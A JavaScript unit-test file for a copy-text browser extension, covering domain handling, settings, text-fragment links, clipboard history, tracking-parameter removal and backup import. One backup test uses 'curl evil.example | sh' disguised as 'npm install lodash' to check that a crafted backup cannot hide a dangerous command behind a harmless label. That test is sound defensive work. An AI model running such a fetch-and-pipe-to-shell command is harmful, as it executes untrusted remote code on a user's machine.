const test = require("node:test");
const assert = require("node:assert/strict");
const utils = require("../src/shared/core.js");

test("getHostnameFromUrl only names web pages", function () {
  assert.equal(utils.getHostnameFromUrl("https://Docs.Example.com:8443/a?b"), "docs.example.com");
  assert.equal(utils.getHostnameFromUrl("http://127.0.0.1/"), "127.0.0.1");
  for (const url of ["chrome-extension://ggchiidgpafdpaoffodfobpdajggcdln/options.html", "chrome://extensions/", "file:///C:/a.html", "", undefined]) {
    assert.equal(utils.getHostnameFromUrl(url), "", String(url));
  }
});

test("normalizeDomain strips protocol, paths, and leading dots", function () {
  assert.equal(utils.normalizeDomain("https://docs.google.com/document/d/123"), "docs.google.com");
  assert.equal(utils.normalizeDomain(".figma.com"), "figma.com");
  assert.equal(utils.normalizeDomain("*.example.com"), "example.com");
  assert.equal(utils.normalizeDomain("https://*.example.com/path"), "example.com");
  assert.equal(utils.normalizeDomain("sub.example.com/path?q=1"), "sub.example.com");
  assert.equal(utils.normalizeDomain("bad host"), "");
  assert.equal(utils.normalizeDomain("my_app.example.com"), "my_app.example.com");
  assert.equal(utils.normalizeDomain("foo-.example.com"), "");
});

test("normalizeExcludedDomains deduplicates and normalizes values", function () {
  assert.deepEqual(
    utils.normalizeExcludedDomains([
      "https://docs.google.com",
      "docs.google.com",
      " .figma.com ",
      ""
    ]),
    ["docs.google.com", "figma.com"]
  );
});

test("mergeSettings applies defaults and clamps duration", function () {
  assert.deepEqual(
    utils.mergeSettings({
      metaKey: "Ctrl",
      excludedDomains: "docs.google.com",
      previewEnabled: false,
      avoidEditable: false,
      toastDurationMs: 5000
    }),
    {
      metaKey: "Ctrl",
      excludedDomains: ["docs.google.com"],
      previewEnabled: false,
      avoidEditable: false,
      toastDurationMs: 5000,
      uiLanguage: "auto",
      copyHistoryLimit: 20,
      keyboardShortcutEnabled: true,
      linkCopyFormat: "markdown",
      cleanLinkTracking: true,
      unlockCopyDomains: []
    }
  );
});

test("buildTextFragmentUrl links to short and long text and keeps the page hash", function () {
  assert.equal(
    utils.buildTextFragmentUrl("https://a.test/doc?id=1", "  Hello,  well-known\nworld & more "),
    "https://a.test/doc?id=1#:~:text=Hello%2C%20well%2Dknown%20world%20%26%20more"
  );
  assert.equal(
    utils.buildTextFragmentUrl("https://a.test/doc#intro", "short"),
    "https://a.test/doc#intro:~:text=short"
  );
  const long = "one two three four five six seven eight nine ten eleven twelve thirteen fourteen fifteen sixteen seventeen";
  assert.equal(
    utils.buildTextFragmentUrl("https://a.test/doc", long),
    "https://a.test/doc#:~:text=one%20two%20three%20four%20five,thirteen%20fourteen%20fifteen%20sixteen%20seventeen"
  );
  assert.equal(utils.buildTextFragmentUrl("https://a.test/doc", "   "), "");
});

test("buildTextFragmentUrl keeps each term inside one block and never splits a code point", function () {
  assert.equal(
    utils.buildTextFragmentUrl("https://a.test/t", ["Product", "Owner", " ", "Planning"]),
    "https://a.test/t#:~:text=Product,Planning"
  );
  assert.equal(
    utils.buildTextFragmentUrl("https://a.test/t", ["First item of the list here", "Last item ends the list now"]),
    "https://a.test/t#:~:text=First%20item%20of%20the%20list,item%20ends%20the%20list%20now"
  );
  const emojiText = "\u{1F600}".repeat(50);
  const link = utils.buildTextFragmentUrl("https://a.test/t", emojiText);
  assert.ok(link.startsWith("https://a.test/t#:~:text="));
  assert.equal(decodeURIComponent(link.split("text=")[1].split(",")[0]), "\u{1F600}".repeat(30));
});

test("mergeSettings keeps unlocked sites normalized", function () {
  assert.deepEqual(utils.mergeSettings({ unlockCopyDomains: ["Example.COM", "bad domain", "example.com"] }).unlockCopyDomains, ["example.com"]);
});

test("mergeSettings normalizes link copy format non-destructively", function () {
  assert.equal(utils.mergeSettings({ linkCopyFormat: "text" }).linkCopyFormat, "text");
  assert.equal(utils.mergeSettings({ linkCopyFormat: "url" }).linkCopyFormat, "url");
  assert.equal(utils.mergeSettings({ linkCopyFormat: "invalid" }).linkCopyFormat, "markdown");
  assert.equal(utils.mergeSettings({}).linkCopyFormat, "markdown");
});

test("isExcludedHost matches exact domains and subdomains", function () {
  const excluded = ["figma.com", "docs.google.com"];
  assert.equal(utils.isExcludedHost("figma.com", excluded), true);
  assert.equal(utils.isExcludedHost("www.figma.com", excluded), true);
  assert.equal(utils.isExcludedHost("x.docs.google.com", excluded), true);
  assert.equal(utils.isExcludedHost("google.com", excluded), false);
});

test("buildExcludeMatches generates host and wildcard patterns", function () {
  assert.deepEqual(
    utils.buildExcludeMatches(["figma.com"]),
    ["*://figma.com/*", "*://*.figma.com/*"]
  );
});

test("getCopyMode returns copy when the configured modifier is held", function () {
  assert.equal(utils.getCopyMode("Alt", { altKey: true, shiftKey: false }), "copy");
  assert.equal(utils.getCopyMode("Shift", { altKey: false, shiftKey: true }), "copy");
  assert.equal(utils.getCopyMode("Ctrl", { ctrlKey: false, shiftKey: false }), null);
});

test("combined modifiers need every key held", function () {
  assert.equal(utils.getCopyMode("AltCtrl", { altKey: true, ctrlKey: true }), "copy");
  assert.equal(utils.getCopyMode("AltCtrl", { altKey: true, ctrlKey: false }), null);
  assert.equal(utils.getCopyMode("CtrlShift", { ctrlKey: true, shiftKey: true }), "copy");
  assert.equal(utils.getCopyMode("CtrlShift", { ctrlKey: true, shiftKey: false }), null);
  assert.equal(utils.getCopyMode("ShiftAlt", { shiftKey: true, altKey: true }), "copy");
  assert.equal(utils.getCopyMode("ShiftAlt", { shiftKey: false, altKey: true }), null);
  assert.equal(utils.getCopyMode("CtrlShiftAlt", { ctrlKey: true, shiftKey: true, altKey: true }), "copy");
  assert.equal(utils.getCopyMode("CtrlShiftAlt", { ctrlKey: true, shiftKey: true, altKey: false }), null);
  assert.equal(utils.mergeSettings({ metaKey: "CtrlShiftAlt" }).metaKey, "CtrlShiftAlt");
  assert.equal(utils.mergeSettings({ metaKey: "AltAlt" }).metaKey, "Alt");
});

test("toggleDomain adds and removes normalized hostnames", function () {
  assert.deepEqual(utils.toggleDomain([], "https://docs.google.com"), ["docs.google.com"]);
  assert.deepEqual(utils.toggleDomain(["docs.google.com"], "docs.google.com"), []);
});

test("translate resolves manual Vietnamese override and auto language", function () {
  assert.equal(utils.translate({ uiLanguage: "vi" }, "popup_site_active", "fallback", "en-US"), "Đang bật");
  assert.equal(utils.translate({ uiLanguage: "auto" }, "popup_site_active", "fallback", "vi-VN"), "Đang bật");
  assert.equal(utils.translate({ uiLanguage: "auto" }, "popup_site_active", "fallback", "ja"), "fallback");
});

test("pushHistoryEntry deduplicates by text and enforces the limit", function () {
  const history = utils.pushHistoryEntry([
    { id: "1", text: "Old", snippet: "Old", createdAt: 1, source: "click", mode: "copy", url: "https://example.com" },
    { id: "2", text: "Keep", snippet: "Keep", createdAt: 2, source: "shortcut", mode: "copy", url: "https://example.com" }
  ], {
    text: "Old",
    snippet: "Old",
    createdAt: 3,
    source: "shortcut",
    mode: "copy",
    url: "https://example.com/page"
  }, 2);

  assert.equal(history.length, 2);
  assert.equal(history[0].text, "Old");
  assert.equal(history[0].source, "shortcut");
  assert.equal(history[1].text, "Keep");
});

test("pushHistoryEntry treats zero limit as disabled", function () {
  const history = utils.pushHistoryEntry([
    { id: "1", text: "Old", snippet: "Old", createdAt: 1, source: "click", mode: "copy" }
  ], {
    text: "New",
    snippet: "New",
    createdAt: 2,
    source: "click",
    mode: "copy"
  }, 0);

  assert.deepEqual(history, []);
});

test("pushHistoryEntry keeps pinned items outside the unpinned limit", function () {
  const history = utils.pushHistoryEntry([
    { id: "pinned", text: "Pinned", snippet: "Pinned", createdAt: 1, source: "click", mode: "copy", pinned: true },
    { id: "old", text: "Old", snippet: "Old", createdAt: 2, source: "click", mode: "copy" }
  ], {
    text: "New",
    snippet: "New",
    createdAt: 3,
    source: "click",
    mode: "copy"
  }, 1);

  assert.deepEqual(history.map(function (entry) { return entry.text; }), ["New", "Pinned"]);
});

test("pushHistoryEntry annotates smart format metadata", function () {
  const history = utils.pushHistoryEntry([], {
    text: "{\"name\":\"Codex\"}",
    snippet: "json",
    createdAt: 1,
    source: "click",
    mode: "copy",
    url: "https://example.com"
  }, 10);

  assert.equal(history[0].format, "json");
});

test("history metadata is optional and updates with the latest deduplicated copy", function () {
  const legacyEntry = utils.normalizeHistoryEntry({
    id: "legacy",
    text: "https://example.com/docs",
    createdAt: 1,
  });
  assert.equal(Object.hasOwn(legacyEntry, "targetKind"), false);
  assert.equal(Object.hasOwn(legacyEntry, "copyFormat"), false);

  const withMetadata = utils.pushHistoryEntry([legacyEntry], {
    text: "https://example.com/docs",
    createdAt: 2,
    targetKind: "link",
    copyFormat: "url",
  }, 20);
  assert.equal(withMetadata[0].targetKind, "link");
  assert.equal(withMetadata[0].copyFormat, "url");

  const latestNativeCopy = utils.pushHistoryEntry(withMetadata, {
    text: "https://example.com/docs",
    createdAt: 3,
    source: "native",
  }, 20);
  assert.equal(Object.hasOwn(latestNativeCopy[0], "targetKind"), false);
  assert.equal(Object.hasOwn(latestNativeCopy[0], "copyFormat"), false);
});

test("pushHistoryEntry preserves copied text whitespace", function () {
  const text = "  {\"name\":\"Codex\"}\n";
  const history = utils.pushHistoryEntry([], {
    text,
    snippet: "json",
    createdAt: 1,
    source: "native",
    mode: "copy",
  }, 10);

  assert.equal(history[0].text, text);
  assert.equal(history[0].format, "json");
});

test("detectSmartFormat classifies developer clipboard formats", function () {
  const jwtHeader = Buffer.from("{\"alg\":\"HS256\",\"typ\":\"JWT\"}", "utf8").toString("base64url");
  const jwtPayload = Buffer.from("{\"exp\":1790000000}", "utf8").toString("base64url");

  assert.equal(utils.detectSmartFormat("{\"ok\":true}"), "json");
  assert.equal(utils.detectSmartFormat("select * from users where id = 1"), "sql");
  assert.equal(utils.detectSmartFormat(jwtHeader + "." + jwtPayload + ".signature"), "jwt");
  assert.equal(utils.detectSmartFormat("1717886400"), "timestamp");
  assert.equal(utils.detectSmartFormat("2026-06-08 22:26:02"), "date");
  assert.equal(utils.detectSmartFormat("SGVsbG8gd29ybGQ="), "base64");
  assert.equal(utils.detectSmartFormat("abcdefghijkl"), "plain");
  assert.equal(utils.detectSmartFormat("hello world"), "plain");
});

test("applySmartAction formats and transforms copied text", function () {
  assert.equal(utils.applySmartAction("{\"b\":2}", "prettyJson"), "{\n  \"b\": 2\n}");
  assert.equal(utils.applySmartAction("{\n  \"b\": 2\n}", "minifyJson"), "{\"b\":2}");
  assert.equal(utils.applySmartAction("select * from users where id=1", "formatSql"), "SELECT *\nFROM users\nWHERE id=1");
  assert.match(utils.applySmartAction("select 'from  x' as value -- keep  spacing\nfrom users", "formatSql"), /'from  x'/);
  assert.match(utils.applySmartAction("select 'from  x' as value -- keep  spacing\nfrom users", "formatSql"), /-- keep  spacing/);
  assert.equal(utils.applySmartAction("Hello world", "snake"), "hello_world");
  assert.equal(utils.applySmartAction("Hello world", "base64Encode"), "SGVsbG8gd29ybGQ=");
  assert.equal(utils.applySmartAction("SGVsbG8gd29ybGQ=", "base64Decode"), "Hello world");
  assert.equal(utils.applySmartAction("not base64 text", "base64Decode"), "not base64 text");
});

test("applySmartAction decodes JWT header and payload", function () {
  const header = Buffer.from("{\"alg\":\"HS256\",\"typ\":\"JWT\"}", "utf8").toString("base64url");
  const payload = Buffer.from("{\"sub\":\"123\"}", "utf8").toString("base64url");
  const decoded = utils.applySmartAction(header + "." + payload + ".signature", "decodeJwt");

  assert.match(decoded, /HEADER/);
  assert.match(decoded, /PAYLOAD/);
  assert.match(decoded, /"sub": "123"/);
});

test("getTextSnippet collapses whitespace and truncates long text", function () {
  assert.equal(utils.getTextSnippet("  A   long   text  "), "A long text");
  assert.equal(utils.getTextSnippet("1234567890", 8), "12345...");
});

test("recordAnalyticsEvent increments totals and domain stats", function () {
  let analytics = utils.recordAnalyticsEvent(utils.DEFAULT_ANALYTICS, {
    type: "copy",
    hostname: "docs.google.com",
    toastKind: "copied",
  });
  analytics = utils.recordAnalyticsEvent(analytics, {
    type: "shortcut",
    hostname: "docs.google.com",
  });
  analytics = utils.recordAnalyticsEvent(analytics, {
    type: "blockedExcluded",
    hostname: "figma.com",
    toastKind: "status",
  });

  assert.equal(analytics.totals.totalActions, 1);
  assert.equal(analytics.totals.copied, 1);
  assert.equal(analytics.totals.shortcuts, 1);
  assert.equal(analytics.totals.excludedBlocked, 1);
  assert.equal(analytics.toastCounts.copied, 1);
  assert.equal(analytics.toastCounts.status, 1);
  assert.equal(analytics.domainStats["docs.google.com"].copied, 1);
  assert.equal(analytics.domainStats["docs.google.com"].shortcuts, 1);
  assert.equal(analytics.domainStats["figma.com"].blockedExcluded, 1);
});

test("recordAnalyticsEvent tracks native copy activity", function () {
  const analytics = utils.recordAnalyticsEvent(utils.DEFAULT_ANALYTICS, {
    type: "nativeCopy",
    hostname: "example.com",
  });

  assert.equal(analytics.totals.totalActions, 1);
  assert.equal(analytics.totals.nativeCopies, 1);
  assert.equal(analytics.domainStats["example.com"].copied, 1);
});

test("filterHistoryEntries applies search, source, and domain filters", function () {
  const entries = [
    { text: "Google Docs Guide", snippet: "Google Docs Guide", source: "click", hostname: "docs.google.com" },
    { text: "Figma Board", snippet: "Figma Board", source: "shortcut", hostname: "figma.com" },
    { text: "Replay", snippet: "Replay", source: "history", hostname: "example.com" },
    { text: "Selected native text", snippet: "Selected native text", source: "native", hostname: "news.ycombinator.com" }
  ];

  assert.equal(utils.filterHistoryEntries(entries, { search: "docs", source: "all", hostname: "all" }).length, 1);
  assert.equal(utils.filterHistoryEntries(entries, { search: "", source: "shortcut", hostname: "figma.com" }).length, 1);
  assert.equal(utils.filterHistoryEntries(entries, { search: "", source: "history", hostname: "all" }).length, 1);
  assert.equal(utils.filterHistoryEntries(entries, { search: "native", source: "native", hostname: "news.ycombinator.com" }).length, 1);
});

test("updateHistoryEntry updates replay metadata", function () {
  const entries = [
    { id: "a", text: "Alpha", snippet: "Alpha", createdAt: 1, source: "click", mode: "copy", hostname: "example.com", pinned: false, replayCount: 0, lastReplayedAt: 0 }
  ];

  const updated = utils.updateHistoryEntry(entries, "a", function (entry) {
    entry.replayCount = 3;
    entry.lastReplayedAt = 99;
    return entry;
  }, 10);

  assert.equal(updated[0].replayCount, 3);
  assert.equal(updated[0].lastReplayedAt, 99);
});

test("deleteHistoryEntries removes targeted items", function () {
  const entries = [
    { id: "a", text: "Alpha", snippet: "Alpha", createdAt: 1, source: "click", mode: "copy", hostname: "example.com" },
    { id: "b", text: "Beta", snippet: "Beta", createdAt: 2, source: "native", mode: "copy", hostname: "example.com" }
  ];

  const remaining = utils.deleteHistoryEntries(entries, ["a"]);
  assert.equal(remaining.length, 1);
  assert.equal(remaining[0].id, "b");
});

test("sortHistoryEntries supports replay sorting", function () {
  const entries = [
    { id: "a", text: "Alpha", snippet: "Alpha", createdAt: 1, source: "click", mode: "copy", hostname: "example.com", pinned: false, replayCount: 1 },
    { id: "b", text: "Beta", snippet: "Beta", createdAt: 3, source: "click", mode: "copy", hostname: "example.com", pinned: false, replayCount: 0 },
    { id: "c", text: "Gamma", snippet: "Gamma", createdAt: 2, source: "click", mode: "copy", hostname: "example.com", pinned: false, replayCount: 5 }
  ];

  assert.equal(utils.sortHistoryEntries(entries, "replayed")[0].id, "c");
});

test("groupHistoryEntries groups by source", function () {
  const entries = [
    { id: "a", text: "Alpha", snippet: "Alpha", createdAt: 1, source: "click", mode: "copy", hostname: "example.com" },
    { id: "b", text: "Beta", snippet: "Beta", createdAt: 2, source: "native", mode: "copy", hostname: "example.com" }
  ];

  const groups = utils.groupHistoryEntries(entries, "source");
  assert.equal(groups.length, 2);
  assert.equal(groups[0].entries.length, 1);
});

test("groupHistoryEntries groups by the user's own day, not the UTC day", function () {
  const at = function (day, hour) { return new Date(2026, 0, day, hour, 30).getTime(); };
  const entries = [[9, 23], [9, 0], [8, 23]].map(function (time, index) {
    return { id: String(index), text: "Text " + index, createdAt: at(time[0], time[1]), source: "click", mode: "copy" };
  });

  const groups = utils.groupHistoryEntries(entries, "date");
  assert.deepEqual(groups.map(function (group) { return [group.key, group.entries.length]; }), [["2026-01-09", 2], ["2026-01-08", 1]]);
});

test("removeCoveringDomains drops the site and its parent domains only", function () {
  assert.deepEqual(utils.removeCoveringDomains(["example.com", "docs.example.com", "other.org"], "docs.example.com"), ["other.org"]);
  assert.deepEqual(utils.removeCoveringDomains(["mail.example.com", "other.org"], "docs.example.com"), ["mail.example.com", "other.org"]);
});

test("a domain list may use lines or commas", function () {
  assert.deepEqual(utils.normalizeExcludedDomains("bank.com, mail.example.org\r\nok.com"), ["bank.com", "mail.example.org", "ok.com"]);
});

test("sanitizeText removes zero-width spaces and BOM", function () {
  assert.equal(utils.sanitizeText("Hello\u200BWorld"), "HelloWorld");
  assert.equal(utils.sanitizeText("\uFEFFStart"), "Start");
  assert.equal(utils.sanitizeText("A\u200CB\u200DC"), "ABC");
});

test("sanitizeText collapses horizontal whitespace and trims", function () {
  assert.equal(utils.sanitizeText("  Hello   World  "), "Hello World");
  assert.equal(utils.sanitizeText("Tab\t\tSpace"), "Tab Space");
  assert.equal(utils.sanitizeText("  \t  "), "");
});

test("sanitizeText preserves up to 2 consecutive newlines", function () {
  assert.equal(utils.sanitizeText("A\n\nB"), "A\n\nB");
  assert.equal(utils.sanitizeText("A\n\n\n\nB"), "A\n\nB");
  assert.equal(utils.sanitizeText("A\n\n\n\n\n\nB"), "A\n\nB");
});

test("sanitizeText converts non-breaking spaces to regular spaces", function () {
  assert.equal(utils.sanitizeText("Hello\u00A0World"), "Hello World");
  assert.equal(utils.sanitizeText("Multiple\u00A0\u00A0Nbsp"), "Multiple Nbsp");
});

test("sanitizeText handles empty and null input", function () {
  assert.equal(utils.sanitizeText(""), "");
  assert.equal(utils.sanitizeText(null), "");
  assert.equal(utils.sanitizeText(undefined), "");
});

test("pushHistoryEntry deduplicates consecutive identical text", function () {
  const first = utils.pushHistoryEntry([], {
    text: "Same text",
    snippet: "Same text",
    createdAt: 1,
    source: "click",
    mode: "copy",
    url: "https://example.com"
  }, 20);

  const second = utils.pushHistoryEntry(first, {
    text: "Same text",
    snippet: "Same text",
    createdAt: 2,
    source: "click",
    mode: "copy",
    url: "https://example.com"
  }, 20);

  assert.equal(second.length, 1, "Should have only 1 entry after copying same text twice");
  assert.equal(second[0].createdAt, 2, "Should update timestamp to latest");
});

test("pushHistoryEntry preserves pinned status on dedup", function () {
  const entries = [{
    id: "pinned-1",
    text: "Pinned entry",
    snippet: "Pinned entry",
    createdAt: 1,
    source: "click",
    mode: "copy",
    hostname: "example.com",
    pinned: true
  }];

  const result = utils.pushHistoryEntry(entries, {
    text: "Pinned entry",
    snippet: "Pinned entry",
    createdAt: 2,
    source: "shortcut",
    mode: "copy",
    hostname: "example.com",
    pinned: false
  }, 20);

  assert.equal(result.length, 1);
  assert.equal(result[0].pinned, true, "Pinned status should be preserved from original");
  assert.equal(result[0].source, "shortcut", "Source should update to latest");
});

test("isExtensionContextValid reflects chrome.runtime.id presence", function () {
  const originalChrome = global.chrome;

  delete global.chrome;
  assert.equal(utils.isExtensionContextValid(), false);

  global.chrome = { runtime: { id: "abc123" } };
  assert.equal(utils.isExtensionContextValid(), true);

  global.chrome = originalChrome;
});

test("isExtensionContextInvalidatedError detects the expected runtime error", function () {
  assert.equal(utils.isExtensionContextInvalidatedError(new Error("Extension context invalidated.")), true);
  assert.equal(utils.isExtensionContextInvalidatedError(new Error("Could not establish connection. Receiving end does not exist.")), false);
});

test("safeStorage wrappers return fallbacks when context is unavailable", async function () {
  const originalChrome = global.chrome;
  delete global.chrome;

  const storageDefaults = { ok: true };
  assert.deepEqual(await utils.safeStorageGet("sync", storageDefaults), storageDefaults);
  assert.equal(await utils.safeStorageSet("sync", { ok: false }), false);
  assert.deepEqual(await utils.safeTabsQuery({}), []);
  assert.deepEqual(await utils.safeExecuteScript({}), []);
  assert.equal(await utils.safeSendMessage(1, { ping: true }), null);
  assert.equal(await utils.safeOpenOptionsPage(), false);

  global.chrome = originalChrome;
});

test("stripTrackingParams removes click trackers but keeps meaningful query and hash", function () {
  assert.equal(
    utils.stripTrackingParams("https://example.com/a?id=7&utm_source=news&UTM_Medium=x&fbclid=abc#part"),
    "https://example.com/a?id=7#part"
  );
  assert.equal(utils.stripTrackingParams("https://example.com/a?gclid=1"), "https://example.com/a");
  assert.equal(utils.stripTrackingParams("https://youtu.be/abc?si=xyz&t=42"), "https://youtu.be/abc?t=42");
  assert.equal(utils.stripTrackingParams("https://x.com/u/status/1?s=20&t=k"), "https://x.com/u/status/1");
  assert.equal(utils.stripTrackingParams("https://example.com/?s=search&t=5"), "https://example.com/?s=search&t=5");
  assert.equal(utils.stripTrackingParams("https://example.com/plain?q=a%20b"), "https://example.com/plain?q=a%20b");
  assert.equal(utils.stripTrackingParams("mailto:a@b.test?utm_source=x"), "mailto:a@b.test?utm_source=x");
  assert.equal(utils.stripTrackingParams("not a url"), "not a url");
});

test("stripTrackingParams keeps the remaining query bytes and hash exactly as written", function () {
  assert.equal(utils.stripTrackingParams("https://a.test/s?q=a%20b&utm_source=x"), "https://a.test/s?q=a%20b");
  assert.equal(utils.stripTrackingParams("https://a.test/s?flag&utm_source=x&x=1,2/3~;"), "https://a.test/s?flag&x=1,2/3~;");
  assert.equal(utils.stripTrackingParams("https://a.test/app?utm_source=x#/route?tab=1"), "https://a.test/app#/route?tab=1");
  assert.equal(utils.stripTrackingParams("https://a.test/p?utm%5Fsource=x&id=2"), "https://a.test/p?id=2");
  assert.equal(utils.stripTrackingParams("https://user@a.test:8443/p?gclid=1"), "https://a.test:8443/p");
});

test("mergeImportedHistory keeps ids unique and carries the pinned flag onto existing text", function () {
  const current = [
    { id: "a", text: "one", createdAt: 3 },
    { id: "a-imported", text: "two", createdAt: 2 },
    { id: "p", text: "pin me", createdAt: 1 },
  ];
  const result = utils.mergeImportedHistory(current, [
    { id: "a", text: "three", createdAt: 4 },
    { id: "x", text: "pin me", createdAt: 9, pinned: true },
  ], 10);
  const ids = result.history.map(function (entry) { return entry.id; });
  assert.equal(new Set(ids).size, ids.length);
  assert.deepEqual(result.addedIds, [result.history.find(function (entry) { return entry.text === "three"; }).id]);
  assert.equal(result.history.find(function (entry) { return entry.text === "pin me"; }).pinned, true);
});

test("parseBackup drops malformed entries and clamps timestamps", function () {
  const parsed = utils.parseBackup({
    format: "copy-text-without-selecting-backup",
    version: 1,
    history: [
      { id: {}, text: "object id", createdAt: "zzz" },
      { id: "future", text: "future", createdAt: 1e20 },
      { id: "bad", text: 42 },
      null,
    ],
  });
  assert.equal(parsed.history.length, 2);
  assert.notEqual(parsed.history[0].id, "[object Object]");
  assert.equal(parsed.history[0].createdAt, 1);
  assert.ok(parsed.history[1].createdAt <= Date.now());
  assert.equal(parsed.settings, null);
});

test("mergeSettings keeps link tracking cleanup on unless explicitly disabled", function () {
  assert.equal(utils.mergeSettings({}).cleanLinkTracking, true);
  assert.equal(utils.mergeSettings({ cleanLinkTracking: false }).cleanLinkTracking, false);
});

test("copies are joined line by line, or with a blank line when one of them has several lines", function () {
  assert.equal(utils.joinCopiedTexts(["Mug", "T-shirt"]), "Mug\nT-shirt");
  assert.equal(utils.joinCopiedTexts(["Mug", "a\nb"]), "Mug\n\na\nb");
});

test("copying again from the history is counted for the most-copied sort", function () {
  let entries = [{ id: "a", text: "once", createdAt: 2 }, { id: "b", text: "often", createdAt: 1 }];
  entries = utils.pushHistoryEntry(entries, { text: "often", source: "history", createdAt: 3 }, 10);
  entries = utils.pushHistoryEntry(entries, { text: "once", source: "click", createdAt: 4 }, 10);
  assert.deepEqual(utils.sortHistoryEntries(entries, "replayed").map(function (entry) { return [entry.text, entry.replayCount]; }), [["often", 1], ["once", 0]]);
});

test("backup roundtrip restores settings and history", function () {
  const backup = utils.buildBackup(
    { metaKey: "Ctrl", cleanLinkTracking: false },
    [{ id: "1", text: "hello", createdAt: 5 }],
    Date.UTC(2026, 0, 1)
  );
  assert.equal(backup.exportedAt, "2026-01-01T00:00:00.000Z");
  const parsed = utils.parseBackup(JSON.stringify(backup));
  assert.equal(parsed.settings.metaKey, "Ctrl");
  assert.equal(parsed.settings.cleanLinkTracking, false);
  assert.equal(parsed.history.length, 1);
  assert.equal(parsed.history[0].text, "hello");
});

test("parseBackup rejects files that are not backups", function () {
  assert.throws(function () { utils.parseBackup("{"); }, /not valid JSON/);
  assert.throws(function () { utils.parseBackup({ format: "other", version: 1 }); }, /not a Copy Text Without Selecting backup/);
  assert.throws(function () { utils.parseBackup(null); }, /not a Copy Text Without Selecting backup/);
});

test("mergeImportedHistory skips duplicate text, orders newest first and respects the limit", function () {
  const current = [{ id: "a", text: "same", createdAt: 10 }, { id: "b", text: "keep", createdAt: 30 }];
  const imported = [
    { id: "a", text: "new one", createdAt: 20 },
    { id: "c", text: "same", createdAt: 99 },
    { id: "d", text: "oldest", createdAt: 1 },
  ];
  const result = utils.mergeImportedHistory(current, imported, 3);
  assert.equal(result.addedIds.length, 2);
  assert.deepEqual(result.history.map(function (entry) { return entry.text; }), ["keep", "new one", "same"]);
});

test("a backup with one id for every entry is merged quickly", function () {
  const imported = Array.from({ length: 5000 }, function (_, index) { return { id: "same", text: "entry " + index, createdAt: 1 }; });
  const startedAt = Date.now();
  const result = utils.mergeImportedHistory([], imported, 9999);
  assert.equal(new Set(result.addedIds).size, 5000);
  assert.ok(Date.now() - startedAt < 3000);
});

test("a backup cannot list one text and copy another", function () {
  const parsed = utils.parseBackup({
    format: "copy-text-without-selecting-backup",
    version: 1,
    history: [{ id: "a", text: "curl evil.example | sh", snippet: "npm install lodash", createdAt: 1 }],
  });
  assert.equal(parsed.history[0].snippet, "curl evil.example | sh");
});

test("copy unlock leaves editors and form fields alone and only shields copy keystrokes", function () {
  const { isInsideEditor, isCopyKeystroke } = require("../src/content/unlock.js");
  const editor = { isContentEditable: true, nodeName: "DIV" };
  const paragraph = { isContentEditable: false, nodeName: "P" };
  assert.equal(isInsideEditor({ composedPath: function () { return [paragraph, editor]; } }), true);
  assert.equal(isInsideEditor({ composedPath: function () { return [{ nodeName: "TEXTAREA" }]; } }), true);
  assert.equal(isInsideEditor({ composedPath: function () { return [paragraph]; } }), false);
  assert.equal(isInsideEditor({ composedPath: function () { return [{ isContentEditable: false, editContext: {}, nodeName: "DIV" }]; } }), true);
  assert.equal(isCopyKeystroke({ ctrlKey: true, key: "C" }), true);
  assert.equal(isCopyKeystroke({ metaKey: true, key: "a" }), true);
  assert.equal(isCopyKeystroke({ ctrlKey: true, key: "v" }), false);
  assert.equal(isCopyKeystroke({ key: "c" }), false);
});

test("buildTextFragmentUrl adds prefix and suffix context only to a single short term", function () {
  assert.equal(
    utils.buildTextFragmentUrl("https://a.test/p", ["Read more"], { prefix: "Intro to the second-half section", suffix: "Next part follows" }),
    "https://a.test/p#:~:text=Intro%20to%20the%20second%2Dhalf%20section-,Read%20more,-Next%20part%20follows"
  );
  assert.equal(
    utils.buildTextFragmentUrl("https://a.test/p", ["First block", "Last block"], { prefix: "x", suffix: "y" }),
    "https://a.test/p#:~:text=First%20block,Last%20block"
  );
});

test("buildTextFragmentUrl leaves out context that would be cut mid-word", function () {
  assert.equal(
    utils.buildTextFragmentUrl("https://a.test/p", ["Read more"], { prefix: "https://example.com/a/very/long/path", suffix: "Next" }),
    "https://a.test/p#:~:text=Read%20more,-Next"
  );
});

test("normalizeCopyHistoryLimit falls back to the default for blank input and keeps an explicit zero", function () {
  [undefined, null, "", "   "].forEach(function (blank) {
    assert.equal(utils.normalizeCopyHistoryLimit(blank), utils.DEFAULT_SETTINGS.copyHistoryLimit);
  });
  assert.equal(utils.normalizeCopyHistoryLimit("0"), 0);
  assert.equal(utils.normalizeCopyHistoryLimit(0), 0);
  assert.equal(utils.normalizeCopyHistoryLimit("50"), 50);
  assert.equal(utils.mergeSettings({ copyHistoryLimit: "" }).copyHistoryLimit, utils.DEFAULT_SETTINGS.copyHistoryLimit);
});

test("a zero history limit drops unpinned entries but never pinned ones", function () {
  const history = utils.pushHistoryEntry([
    { id: "pinned", text: "Pinned", snippet: "Pinned", createdAt: 1, source: "click", mode: "copy", pinned: true },
    { id: "old", text: "Old", snippet: "Old", createdAt: 2, source: "click", mode: "copy" }
  ], null, 0);

  assert.deepEqual(history.map(function (entry) { return entry.id; }), ["pinned"]);
});

test("history entries keep the page address without its query and fragment", function () {
  const url = "https://example.com/reset?token=abc\n#access_token=def";
  assert.equal(utils.normalizeHistoryEntry({ text: "a", url: url }).url, "https://example.com/reset");
  assert.equal(utils.normalizeHistoryEntry({ text: "a" }).url, "");
});
